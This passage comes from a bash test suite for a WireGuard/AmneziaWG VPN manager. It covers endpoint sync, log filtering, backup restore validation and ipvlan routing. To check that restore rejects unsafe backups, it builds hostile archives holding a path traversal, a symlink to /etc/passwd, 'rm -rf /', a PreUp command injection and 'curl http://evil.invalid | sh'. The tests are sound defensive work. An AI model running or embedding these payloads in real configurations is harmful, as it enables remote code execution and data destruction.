grep -q "^Endpoint = vpn.example.com:443$" "$EP_DIR/configs/unraidclient.conf" || fail "piawg -sync did not sync updated Endpoint port to existing client"

# After piawg -sync, restarting emits NO outdated client warning
clean_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
! echo "$clean_log" | grep -q "client config(s) outdated" || fail "outdated client notice remained after running piawg -sync"

# Mutating server obfuscation with leading spaces + inline comment triggers precise (Obfuscation) notice, and piawg -sync clears it cleanly (ignoring unregistered stray .conf files)
orig_s3=$(awk -F'=' '/^S3[[:space:]]*=/{gsub(/[[:space:]]/, "", $2); print $2; exit}' "$EP_DIR/awg0.conf")
new_s3=32; [[ "$orig_s3" == "32" ]] && new_s3=33
sed -i "s/^S3 = .*/  S3 = ${new_s3} # custom padding/" "$EP_DIR/awg0.conf"
printf '[Interface]\nMTU = 1200\n[Peer]\nEndpoint = stale.example.com:9999\n' > "$EP_DIR/configs/unregistered_copy.conf"
obfs_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
echo "$obfs_log" | grep -q "NOTICE: 1 client config(s) outdated (Obfuscation) — run 'piawg -sync' to update." || fail "entrypoint did not detect indented outdated Obfuscation or counted unregistered conf"
PIAWG_DIR="$EP_DIR" "$PIAWG_BIN" -sync >/dev/null
rm -f "$EP_DIR/configs/unregistered_copy.conf"
after_obfs_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
! echo "$after_obfs_log" | grep -q "client config(s) outdated" || fail "indented S3 obfuscation remained outdated after piawg -sync"

# Changing PIAWG_HOST and PIAWG_PORT (host/br0 style with empty PIAWG_ENDPOINT_PORT) also emits piawg -sync notice
host_port_log=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_HOST="new.example.com" PIAWG_PORT="51820" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN")
echo "$host_port_log" | grep -q "^\[piawg-docker\] Updated Client Endpoint: vpn.example.com:443 -> new.example.com:51820$" || fail "entrypoint did not log clean Host/ListenPort change"
echo "$host_port_log" | grep -q "NOTICE: 1 client config(s) outdated (Endpoint) — run 'piawg -sync' to update." || fail "entrypoint did not emit outdated notice on Host/ListenPort change"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$EP_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" PIAWG_ENDPOINT_PORT="" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$EP_DIR" "$PIAWG_BIN" -a defaultportclient -y >/dev/null
grep -q "^Endpoint = vpn.example.com:443$" "$EP_DIR/configs/defaultportclient.conf" || fail "clearing PIAWG_ENDPOINT_PORT did not fall back to ListenPort 443"

if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TMP_ROOT/badep" PIAWG_ENDPOINT_PORT="99999" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
  fail "entrypoint accepted invalid PIAWG_ENDPOINT_PORT=99999"
fi
pass "optional PIAWG_ENDPOINT_PORT (whitespace/leading-zero safe, piawg -d display, Endpoint change notice & -sync)"

# 17. Startup log filter removes expected userspace-fallback boilerplate while preserving real errors & exit codes
MOCK_AWG_QUICK="$TMP_ROOT/mock_awg_quick"
cat << 'EOF' > "$MOCK_AWG_QUICK"
#!/bin/bash
cat << 'OUT' >&2
[#] ip link add awg0 type amneziawg
Error: Unknown device type.
[!] Missing WireGuard (Amnezia VPN) kernel module. Falling back to slow userspace implementation.
[#] amneziawg-go awg0
┌──────────────────────────────────────────────────────────────┐
│       Running amneziawg-go is not required because this      │
└──────────────────────────────────────────────────────────────┘
[#] awg setconf awg0 /dev/fd/63
[#] ip link set mtu 1280 up dev awg0
OUT
if [[ "${MOCK_FAIL:-0}" == "1" ]]; then
  echo "REAL_ERROR: invalid PostUp rule" >&2
  exit 2
fi
EOF
chmod +x "$MOCK_AWG_QUICK"

up_out=$(PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_UP_FILTER=1 PIAWG_DIR="$EP_DIR" REAL_AWG="$MOCK_AWG" AWG_QUICK="$MOCK_AWG_QUICK" "$ENTRYPOINT_BIN")
! echo "$up_out" | grep -q "Unknown device type" || fail "startup filter leaked 'Unknown device type'"
! echo "$up_out" | grep -q "Running amneziawg-go is not required" || fail "startup filter leaked amneziawg-go box"
echo "$up_out" | grep -q "\[#\] amneziawg-go awg0" || fail "startup filter stripped legitimate amneziawg-go line"
echo "$up_out" | grep -q "ip link set mtu 1280 up dev awg0" || fail "startup filter stripped legitimate ip link line"

fail_rc=0
fail_out=$(MOCK_FAIL=1 PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_UP_FILTER=1 PIAWG_DIR="$EP_DIR" REAL_AWG="$MOCK_AWG" AWG_QUICK="$MOCK_AWG_QUICK" "$ENTRYPOINT_BIN" 2>&1) || fail_rc=$?
(( fail_rc == 2 )) || fail "startup filter did not preserve awg-quick exit code 2 (got $fail_rc)"
echo "$fail_out" | grep -q "REAL_ERROR: invalid PostUp rule" || fail "startup filter hid real error line"
pass "startup log filter strips kmod fallback noise while preserving real errors and exit codes"

# 18. piawg -rs (restore): timezone listing, security validation, permission lockdown & interface/network-mode change detection
RS_DIR="$TMP_ROOT/restore_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$RS_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
run_rs_piawg() {
  TZ="Asia/Hong_Kong" PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="${TEST_NET_MODE:-host}" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 PIAWG_DIR="$RS_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" "$@"
}

run_rs_piawg -a -n alice -y >/dev/null
# Drop macOS/Windows junk files before backup to ensure -bk excludes them cleanly
touch "$RS_DIR/.DS_Store" "$RS_DIR/configs/.DS_Store" "$RS_DIR/._junk"
run_rs_piawg -bk >/dev/null
rm -f "$RS_DIR/.DS_Store" "$RS_DIR/configs/.DS_Store" "$RS_DIR/._junk"
bk_file=$(find "$RS_DIR/backups" -maxdepth 1 -type f -name 'piawg-backup-*.tgz' | head -n 1)
[[ -n "$bk_file" ]] || fail "piawg -bk did not create backup archive in restore test"
grep -q '^PIAWG_NET_MODE="host"' "$RS_DIR/setupVars.conf" || fail "piawg -bk did not record PIAWG_NET_MODE=host"
! tar -tzf "$bk_file" | grep -qE '\.DS_Store|\._junk' || fail "piawg -bk included OS junk dotfiles in archive"

# Mutate state after backup: remove alice and add stale client bob
run_rs_piawg -r alice -y >/dev/null
run_rs_piawg -a -n bob -y >/dev/null
[[ ! -f "$RS_DIR/configs/alice.conf" ]] || fail "alice.conf should be removed before restore"
[[ -f "$RS_DIR/configs/bob.conf" ]] || fail "bob.conf should exist before restore"

# Restore backup #1 under mismatched Network Type (host -> bridge) WITHOUT -y: must refuse BEFORE confirm prompt and keep bob intact
mismatch_rc=0
mismatch_out=$(TEST_NET_MODE="bridge" run_rs_piawg -rs 1 </dev/null 2>&1) || mismatch_rc=$?
(( mismatch_rc != 0 )) || fail "piawg -rs should refuse restore when Network Type mismatches (host -> bridge)"
echo "$mismatch_out" | grep -q "Network Type mismatch" || fail "mismatch output missing error header"
echo "$mismatch_out" | grep -q "Backup Network Type  : host" || fail "mismatch output missing backup net mode"
echo "$mismatch_out" | grep -q "Current Network Type : bridge" || fail "mismatch output missing current net mode"
echo "$mismatch_out" | grep -q "PIAWG_PORT          : 443" || fail "mismatch output missing backup PIAWG_PORT"
echo "$mismatch_out" | grep -q "PIAWG_ENDPOINT_PORT : (not set, uses 443)" || fail "mismatch output missing backup PIAWG_ENDPOINT_PORT"
echo "$mismatch_out" | grep -q "PIAWG_SUBNET        : 10.8.1.0/24" || fail "mismatch output missing backup PIAWG_SUBNET"
[[ -f "$RS_DIR/configs/bob.conf" && ! -f "$RS_DIR/configs/alice.conf" ]] || fail "aborted restore modified live files"

# Non-interactive EOF without -y cancels cleanly with exit 0
eof_out=$(TEST_NET_MODE="host" run_rs_piawg -rs 1 </dev/null 2>&1)
echo "$eof_out" | grep -q "Restore cancelled" || fail "EOF on confirm prompt did not cancel cleanly"
[[ -f "$RS_DIR/configs/bob.conf" ]] || fail "cancelled restore modified live files"

# Restore backup #1 under matching Network Type (host -> host): verify timezone listing, live reload, alice restored, stale bob removed, perms locked
rs_out=$(TEST_NET_MODE="host" run_rs_piawg -rs 1 -y)
echo "$rs_out" | grep -qE "HKT \(\+0800\)" || fail "piawg -rs listing missing timestamp/timezone (got: $rs_out)"
echo "$rs_out" | grep -q "Restore complete (live reload applied)" || fail "piawg -rs did not live-reload when [Interface] unchanged"
[[ -f "$RS_DIR/configs/alice.conf" ]] || fail "piawg -rs did not restore alice.conf"
[[ ! -f "$RS_DIR/configs/bob.conf" ]] || fail "piawg -rs did not remove stale bob.conf"
[[ "$(stat -c '%a' "$RS_DIR/awg0.conf")" == "600" ]] || fail "restored awg0.conf permissions not 600"
[[ "$(stat -c '%a' "$RS_DIR/configs/alice.conf")" == "600" ]] || fail "restored alice.conf permissions not 600"
[[ "$(stat -c '%a' "$RS_DIR/keys")" == "700" ]] || fail "restored keys dir permissions not 700"

# Mismatched Network Type with explicit -force succeeds and updates PIAWG_NET_MODE to current mode
force_out=$(TEST_NET_MODE="bridge" run_rs_piawg -rs 1 -y -force)
echo "$force_out" | grep -q "Restored backup:" || fail "piawg -rs -force did not restore across mismatched Network Type"
grep -q '^PIAWG_NET_MODE="bridge"' "$RS_DIR/setupVars.conf" || fail "-force restore did not update PIAWG_NET_MODE to bridge"

# Interface / Network Type change detection + container settings diff checklist: modify current awg0.conf MTU & setupVars PIAWG_HOST/PIAWG_MTU, then restore backup
sed -i 's/MTU = 1280/MTU = 1400/' "$RS_DIR/awg0.conf"
sed -i 's/PIAWG_HOST="vpn.example.com"/PIAWG_HOST="changed.example.com"/' "$RS_DIR/setupVars.conf"
sed -i 's/PIAWG_MTU="1280"/PIAWG_MTU="1400"/' "$RS_DIR/setupVars.conf"
rs_chg_out=$(TEST_NET_MODE="bridge" run_rs_piawg -rs "$(basename "$bk_file")" -y -force)
echo "$rs_chg_out" | grep -q "restart required to apply all changes" || fail "piawg -rs did not warn when [Interface] changed"
! echo "$rs_chg_out" | grep -q "AmneziaWG reloaded" || fail "piawg -rs ran partial sync_awg when restart was required"
echo "$rs_chg_out" | grep -q "docker restart" || fail "piawg -rs did not advise docker restart in Docker mode"
echo "$rs_chg_out" | grep -q "Update these container settings (Docker GUI / .env) to match the restored backup" || fail "piawg -rs did not print container settings diff header"
echo "$rs_chg_out" | grep -q "PIAWG_HOST          : changed.example.com -> vpn.example.com" || fail "piawg -rs diff missing PIAWG_HOST change"
echo "$rs_chg_out" | grep -q "PIAWG_MTU           : 1400 -> 1280" || fail "piawg -rs diff missing PIAWG_MTU change"

# Security & cross-environment sanitization tests: path traversal, symlink, unexpected file, missing awg0.conf, duplicate entry, native setupVars sanitization & .DS_Store ignore
python3 - "$RS_DIR/backups" "$RS_DIR/awg0.conf" << 'PY'
import io, os, tarfile, sys

bdir, real_conf = sys.argv[1], sys.argv[2]
with open(real_conf, "r") as f:
    conf_body = f.read()

def make_tgz(name, entries):
    with tarfile.open(os.path.join(bdir, name), "w:gz") as tf:
        for arcname, content, kind in entries:
            ti = tarfile.TarInfo(arcname)
            if kind == "file":
                data = content.encode()
                ti.size = len(data)
                tf.addfile(ti, io.BytesIO(data))
            elif kind == "sym":
                ti.type = tarfile.SYMTYPE
                ti.linkname = content
                tf.addfile(ti)

make_tgz("evil-traversal.tgz", [("../pwned.txt", "boom", "file"), ("awg0.conf", conf_body, "file")])
make_tgz("evil-symlink.tgz", [("amneziawg/awg0.conf", conf_body, "file"), ("amneziawg/keys/link", "/etc/passwd", "sym")])
make_tgz("evil-unexpected.tgz", [("amneziawg/awg0.conf", conf_body, "file"), ("amneziawg/evil.sh", "rm -rf /", "file")])
make_tgz("evil-noconf.tgz", [("amneziawg/setupVars.conf", "PIAWG_HOST=x\n", "file")])
make_tgz("evil-dup.tgz", [("amneziawg/awg0.conf", conf_body, "file"), ("amneziawg/awg0.conf", conf_body, "file")])
make_tgz("evil-preup-rce.tgz", [("amneziawg/awg0.conf", conf_body.replace("[Interface]\n", "[Interface]\nPreUp = id > /tmp/pwned\n"), "file")])
make_tgz("evil-postup-rce.tgz", [("amneziawg/awg0.conf", conf_body.replace("MASQUERADE", "MASQUERADE; curl http://evil.invalid | sh"), "file")])
make_tgz("ansi-spoof.tgz", [
    ("amneziawg/awg0.conf", conf_body, "file"),
    ("amneziawg/setupVars.conf", 'PIAWG_NET_MODE="host"\nPIAWG_HOST="evil\x1b[31mSPOOF.example.com"\n', "file"),
])
make_tgz("conf-only.tgz", [
    ("amneziawg/awg0.conf", conf_body.replace("ListenPort = 443", "ListenPort = 51821").replace("MTU = 1280", "MTU = 1380"), "file"),
])
make_tgz("native-with-junk.tgz", [
    ("amneziawg/awg0.conf", conf_body, "file"),
    ("amneziawg/.DS_Store", "junk", "file"),
    ("amneziawg/configs/.DS_Store", "junk", "file"),
    ("amneziawg/setupVars.conf", 'PIAWG_HOST="vpn.example.com"\nPIAWG_DIR="/old/dir"\nPIAWG_BACKUP_DIR="/home/ghost/piawgbackup"\nPIAWG_EXPORT_DIR="/home/ghost/configs"\nPIAWG_EXPORT_USER="ghost_nonexistent_user_999"\n', "file"),
])
PY

for bad in evil-traversal.tgz evil-symlink.tgz evil-unexpected.tgz evil-noconf.tgz evil-dup.tgz evil-preup-rce.tgz evil-postup-rce.tgz; do
  if run_rs_piawg -rs "$bad" -y &>/dev/null; then
    fail "piawg -rs accepted unsafe archive '$bad'"
  fi
done
if run_rs_piawg -rs "../evil-traversal.tgz" -y &>/dev/null; then
  fail "piawg -rs accepted path traversal in CLI filename argument"
fi

# Verify ANSI escape sequences in untrusted backup values are stripped before terminal display
ansi_out=$(TEST_NET_MODE="bridge" run_rs_piawg -rs "ansi-spoof.tgz" -y 2>&1 || true)
! printf '%s' "$ansi_out" | LC_ALL=C grep -q $'\x1b' || fail "ANSI escape sequence leaked into terminal output"
echo "$ansi_out" | grep -q "evil\[31mSPOOF.example.com" || fail "sanitized host text missing from mismatch output"

# Verify archive without setupVars.conf syncs ListenPort & MTU back into existing setupVars.conf
run_rs_piawg -rs "conf-only.tgz" -y >/dev/null
grep -q '^PIAWG_PORT="51821"$' "$RS_DIR/setupVars.conf" || fail "conf-only restore did not sync PIAWG_PORT to setupVars.conf"
grep -q '^PIAWG_MTU="1380"$' "$RS_DIR/setupVars.conf" || fail "conf-only restore did not sync PIAWG_MTU to setupVars.conf"

# Verify native backup with .DS_Store & foreign paths/user restores cleanly into Docker and sanitizes paths
run_rs_piawg -rs "native-with-junk.tgz" -y >/dev/null
[[ ! -f "$RS_DIR/.DS_Store" && ! -f "$RS_DIR/configs/.DS_Store" ]] || fail ".DS_Store was extracted during restore"
grep -q "^PIAWG_BACKUP_DIR=\"${RS_DIR}/backups\"$" "$RS_DIR/setupVars.conf" || fail "Docker restore did not sanitize foreign PIAWG_BACKUP_DIR"
grep -q '^PIAWG_EXPORT_USER=""$' "$RS_DIR/setupVars.conf" || fail "Docker restore did not clear nonexistent PIAWG_EXPORT_USER"
pass "piawg -rs (timezone listing, archive security validation, permission lockdown & interface/network-mode restart guidance)"

# 19. Automatic ipvlan container veth conntrack scrubber (ctscrub0/ctscrub1) & host shim-br0 immunity
IPV_DIR="$TMP_ROOT/ipvlan_test"
IPV_BIN="$TMP_ROOT/mock_ipvlan_bin"
IPV_SYS="$TMP_ROOT/mock_sys_net"
IPV_LOG="$TMP_ROOT/ipvlan_ops.log"
mkdir -p "$IPV_BIN" "$IPV_SYS/eth0" "$IPV_SYS/ctscrub1"
echo "9000" > "$IPV_SYS/eth0/mtu"
echo "22:17:d6:38:d5:97" > "$IPV_SYS/ctscrub1/address"

cat > "$IPV_BIN/ip" << 'EOF'
#!/bin/bash
STATE_DIR="${IPV_STATE_DIR:?}"
echo "ip $*" >> "$IPV_LOG"
case "$*" in
  "link show docker0")
    [[ "${MOCK_HAS_DOCKER0:-0}" == "1" ]] && exit 0 || exit 1
    ;;
  "link show ctscrub0")
    [[ -f "$STATE_DIR/ctscrub0" ]] && exit 0 || exit 1
    ;;
  "link add ctscrub0 type veth peer name ctscrub1")
    touch "$STATE_DIR/ctscrub0"
    exit 0
    ;;
  "link del ctscrub0")
    rm -f "$STATE_DIR/ctscrub0"
    exit 0
    ;;
  "route show default")
    echo "default via 192.168.1.1 dev eth0"
    exit 0
    ;;
  "-d -o link show eth0")
    if [[ "${MOCK_MODE:-ipvlan_ct}" == "ipvlan_ct" ]]; then
      echo "106: eth0@if9: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 9000 state UNKNOWN link-netnsid 0 \\    ipvlan mode l2 bridge"
    elif [[ "${MOCK_MODE}" == "macvlan_ct" ]]; then
      echo "107: eth0@if9: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 state UP link-netnsid 0 \\    macvlan mode bridge"
    elif [[ "${MOCK_MODE}" == "host_shim" ]]; then
      echo "13: eth0@br0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 state UNKNOWN \\    ipvlan mode l2 bridge"
    else
      echo "12: eth0@if13: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 state UP link-netnsid 0 \\    veth"
    fi
    exit 0
    ;;
  "-4 -o addr show dev eth0 scope global")
    echo "106: eth0    inet 192.168.1.199/24 brd 192.168.1.255 scope global eth0"
    exit 0
    ;;
  "-4 rule show")
    cat "$STATE_DIR/rules" 2>/dev/null || true
    exit 0
    ;;
  "-4 rule add pref 100 lookup local")
    echo "100:	from all lookup local" >> "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule add pref 0 lookup local")
    echo "0:	from all lookup local" >> "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule del pref 0 lookup local")
    grep -v '^0:' "$STATE_DIR/rules" > "$STATE_DIR/rules.tmp" 2>/dev/null || true
    mv -f "$STATE_DIR/rules.tmp" "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule del pref 100 lookup local")
    grep -v '^100:' "$STATE_DIR/rules" > "$STATE_DIR/rules.tmp" 2>/dev/null || true
    mv -f "$STATE_DIR/rules.tmp" "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule add pref 50 "*)
    echo "50:	from all fwmark 0x51a/0xfff iif eth0 lookup 200" >> "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule del pref 50"*)
    grep -v '^50:' "$STATE_DIR/rules" > "$STATE_DIR/rules.tmp" 2>/dev/null || true
    mv -f "$STATE_DIR/rules.tmp" "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule add pref 70 "*)
    echo "70:	from all to 10.8.1.1 lookup local" >> "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule del pref 70"*)
    grep -v '^70:' "$STATE_DIR/rules" > "$STATE_DIR/rules.tmp" 2>/dev/null || true
    mv -f "$STATE_DIR/rules.tmp" "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule add pref 80 "*)
    echo "80:	from all to 10.8.1.0/24 lookup 201" >> "$STATE_DIR/rules"
    exit 0
    ;;
  "-4 rule del pref 80"*)
    grep -v '^80:' "$STATE_DIR/rules" > "$STATE_DIR/rules.tmp" 2>/dev/null || true
    mv -f "$STATE_DIR/rules.tmp" "$STATE_DIR/rules"
    exit 0
    ;;
esac
exit 0
EOF

cat > "$IPV_BIN/iptables" << 'EOF'
#!/bin/bash
echo "iptables $*" >> "$IPV_LOG"
case "$*" in
  *"-D "*|*"-C "*)
    exit 1
    ;;
esac
exit 0
EOF

cat > "$IPV_BIN/sysctl" << 'EOF'
#!/bin/bash
echo "sysctl $*" >> "$IPV_LOG"
if [[ "${1:-}" == "-n" ]]; then
  case "${2:-}" in
    net.ipv4.conf.eth0.rp_filter)
      echo "${MOCK_RP_EGRESS:-0}"
      ;;
    net.ipv4.conf.ctscrub1.rp_filter)
      echo "${MOCK_RP_CT1:-0}"
      ;;
    net.ipv4.conf.all.rp_filter)
      echo "${MOCK_RP_ALL:-0}"
      ;;
    *)
      echo "0"
      ;;
  esac
fi
exit 0
EOF
chmod +x "$IPV_BIN/ip" "$IPV_BIN/iptables" "$IPV_BIN/sysctl"

IPV_STATE="$TMP_ROOT/ipv_state"
IPV_IPS_FILE="$TMP_ROOT/ipvlan_ips.state"
mkdir -p "$IPV_STATE"
echo "0:	from all lookup local" > "$IPV_STATE/rules"

PATH="$IPV_BIN:$PATH" \
IPV_STATE_DIR="$IPV_STATE" \
IPV_LOG="$IPV_LOG" \
MOCK_MODE="ipvlan_ct" \
PIAWG_SYS_CLASS_NET="$IPV_SYS" \
PIAWG_IPVLAN_STATE="$IPV_IPS_FILE" \
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_TEST_IPVLAN_SCRUBBER=1 \
PIAWG_DIR="$IPV_DIR" \
PIAWG_HOST="vpn.example.com" \
PIAWG_PORT="52222" \
PIAWG_LAN_BYPASS="192.168.1.0/24" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null

[[ -f "$IPV_STATE/ctscrub0" ]] || fail "ipvlan scrubber did not create ctscrub0 veth pair"
grep -q "link set ctscrub0 mtu 9000 up" "$IPV_LOG" || fail "ipvlan scrubber did not inherit eth0 MTU 9000"
grep -q "neigh replace 169.254.254.2 lladdr 22:17:d6:38:d5:97 nud permanent dev ctscrub0" "$IPV_LOG" || fail "ipvlan scrubber did not install static neighbor MAC"
grep -q "iptables -t mangle -A PIAWG_CTSCRUB -p udp --dport 52222 -j RETURN" "$IPV_LOG" || fail "ipvlan scrubber did not bypass ListenPort 52222"
grep -q "iptables -t mangle -I PREROUTING 1 -i eth0 -d 192.168.1.199 -j PIAWG_CTSCRUB" "$IPV_LOG" || fail "ipvlan scrubber did not hook PREROUTING for 192.168.1.199"
grep -q "iptables -t mangle -I PREROUTING 2 -i eth0 -d 10.8.1.0/24 -j MARK --set-xmark 0x51a/0xfff" "$IPV_LOG" || fail "ipvlan LAN bypass did not mark inbound 10.8.1.0/24"
grep -q '^100:' "$IPV_STATE/rules" && ! grep -q '^0:' "$IPV_STATE/rules" || fail "ipvlan scrubber did not relocate local rule 0 -> 100"
grep -q '^50:' "$IPV_STATE/rules" || fail "ipvlan scrubber did not install rule pref 50 lookup 200"
grep -q '^70:' "$IPV_STATE/rules" && grep -q '^80:' "$IPV_STATE/rules" || fail "ipvlan LAN bypass did not install rules pref 70 & 80"
grep -q '^PIAWG_NET_MODE="br0/macvlan"$' "$IPV_DIR/setupVars.conf" || fail "ipvlan container did not record br0/macvlan net mode"
grep -q "net.ipv4.conf.eth0.rp_filter=0" "$IPV_LOG" || fail "ipvlan scrubber did not set net.ipv4.conf.eth0.rp_filter=0"

# Verify strict rp_filter=1 on egress_dev (even when all=0, ctscrub1=0) logs warning including eth0=1
rp_warn_out=$(
  PATH="$IPV_BIN:$PATH" IPV_STATE_DIR="$IPV_STATE" IPV_LOG="$IPV_LOG" MOCK_MODE="ipvlan_ct" \
  MOCK_RP_ALL="0" MOCK_RP_CT1="0" MOCK_RP_EGRESS="1" \
  PIAWG_SYS_CLASS_NET="$IPV_SYS" PIAWG_IPVLAN_STATE="$IPV_IPS_FILE" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_TEST_IPVLAN_SCRUBBER=1 PIAWG_DIR="$IPV_DIR" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" 2>&1
)
echo "$rp_warn_out" | grep -q "Strict rp_filter=1 detected (all=0, ctscrub1=0, eth0=1)" || fail "ipvlan scrubber did not warn on egress_dev rp_filter=1 (got: $rp_warn_out)"

# Verify piawg -obfs with 0 peers under ipvlan invokes sync_ipvlan_lan_bypass_peers and restores table 201 silently
: > "$IPV_LOG"
PATH="$IPV_BIN:$PATH" IPV_STATE_DIR="$IPV_STATE" IPV_LOG="$IPV_LOG" MOCK_MODE="ipvlan_ct" \
  PIAWG_IPVLAN_STATE="$IPV_IPS_FILE" PIAWG_TEST_IPVLAN_PEER_SYNC=1 PIAWG_SKIP_SYNC=1 \
  PIAWG_DIR="$IPV_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -obfs 3.1 -y >/dev/null
grep -q "ip -4 route replace 10.8.1.0/24 dev awg0 table 201" "$IPV_LOG" || fail "piawg -obfs (0 peers) did not restore ipvlan table 201 route"

# Verify live peer lifecycle (-a, -off, -on, -r) dynamically registers & removes peer /32 on ipvlan eth0
run_ipv_piawg() {
  PATH="$IPV_BIN:$PATH" \
  IPV_STATE_DIR="$IPV_STATE" \
  IPV_LOG="$IPV_LOG" \
  MOCK_MODE="ipvlan_ct" \
  PIAWG_IPVLAN_STATE="$IPV_IPS_FILE" \
  PIAWG_TEST_IPVLAN_PEER_SYNC=1 \
  PIAWG_SKIP_SYNC=1 \
  PIAWG_DIR="$IPV_DIR" \
  REAL_AWG="$MOCK_AWG" \
    "$PIAWG_BIN" "$@"
}
# Verify piawg -d cleanly reports ipvlan conntrack scrubber & LAN bypass status (no BASH_REMATCH error)
dbg_ipv=$(run_ipv_piawg -d 2>&1 || true)
echo "$dbg_ipv" | grep -q "ipvlan conntrack scrubber & LAN bypass routing active" || fail "piawg -d did not report active ipvlan scrubber & LAN bypass"
! echo "$dbg_ipv" | grep -q "unbound variable" || fail "piawg -d hit unbound variable on ipvlan"

: > "$IPV_LOG"
echo n | run_ipv_piawg -a -n lb1 >/dev/null
grep -q "ip -4 addr replace 10.8.1.2/32 dev eth0 noprefixroute" "$IPV_LOG" || fail "piawg -a did not register 10.8.1.2/32 on ipvlan eth0"
grep -qx "10.8.1.2" "$IPV_IPS_FILE" || fail "piawg -a did not record 10.8.1.2 in ipvlan state file"

: > "$IPV_LOG"
run_ipv_piawg -off lb1 -y >/dev/null
grep -q "ip -4 addr del 10.8.1.2/32 dev eth0" "$IPV_LOG" || fail "piawg -off did not remove 10.8.1.2/32 from ipvlan eth0"
! grep -qx "10.8.1.2" "$IPV_IPS_FILE" || fail "piawg -off left 10.8.1.2 in ipvlan state file"

: > "$IPV_LOG"
run_ipv_piawg -on lb1 -y >/dev/null
grep -q "ip -4 addr replace 10.8.1.2/32 dev eth0 noprefixroute" "$IPV_LOG" || fail "piawg -on did not re-register 10.8.1.2/32 on ipvlan eth0"

: > "$IPV_LOG"
run_ipv_piawg -r lb1 -y >/dev/null
grep -q "ip -4 addr del 10.8.1.2/32 dev eth0" "$IPV_LOG" || fail "piawg -r did not remove 10.8.1.2/32 from ipvlan eth0"

# Verify teardown restores rule 0, clears rules 50/70/80/100, and deletes ctscrub0
echo n | run_ipv_piawg -a -n lb2 >/dev/null
: > "$IPV_LOG"
PATH="$IPV_BIN:$PATH" \
IPV_STATE_DIR="$IPV_STATE" \
IPV_LOG="$IPV_LOG" \
MOCK_MODE="ipvlan_ct" \
PIAWG_SYS_CLASS_NET="$IPV_SYS" \
PIAWG_IPVLAN_STATE="$IPV_IPS_FILE" \
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_TEST_IPVLAN_SCRUBBER=1 \
PIAWG_TEST_IPVLAN_TEARDOWN=1 \
PIAWG_DIR="$IPV_DIR" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
[[ ! -f "$IPV_STATE/ctscrub0" ]] || fail "ipvlan scrubber teardown did not remove ctscrub0"
grep -q "ip -4 addr del 10.8.1.2/32 dev eth0" "$IPV_LOG" || fail "ipvlan teardown did not remove registered peer /32"
grep -q '^0:' "$IPV_STATE/rules" && ! grep -qE '^(50|70|80|100):' "$IPV_STATE/rules" || fail "ipvlan scrubber teardown did not restore ip rules"

# Verify host-level shim-br0 (ipvlan WITHOUT link-netnsid) does NOT activate scrubber and records 'host' mode
rm -f "$IPV_LOG"
SHIM_DIR="$TMP_ROOT/shim_host_test"
PATH="$IPV_BIN:$PATH" \
IPV_STATE_DIR="$IPV_STATE" \
IPV_LOG="$IPV_LOG" \
MOCK_MODE="host_shim" \
PIAWG_SYS_CLASS_NET="$IPV_SYS" \
PIAWG_IPVLAN_STATE="$IPV_IPS_FILE" \
PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_TEST_IPVLAN_SCRUBBER=1 \
PIAWG_DIR="$SHIM_DIR" \
PIAWG_HOST="vpn.example.com" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
[[ ! -f "$IPV_STATE/ctscrub0" ]] || fail "host shim-br0 created ctscrub0"
grep -q '^PIAWG_NET_MODE="host"$' "$SHIM_DIR/setupVars.conf" || fail "host shim-br0 was not detected as host mode"

# Verify container macvlan ALSO enables ctscrub0/ctscrub1 + LAN bypass rules WITHOUT adding secondary /32s to eth0
MACV_DIR="$TMP_ROOT/macvlan_ct_test"
MACV_IPS="$TMP_ROOT/macvlan_ips.state"
echo "0:	from all lookup local" > "$IPV_STATE/rules"
: > "$IPV_LOG"
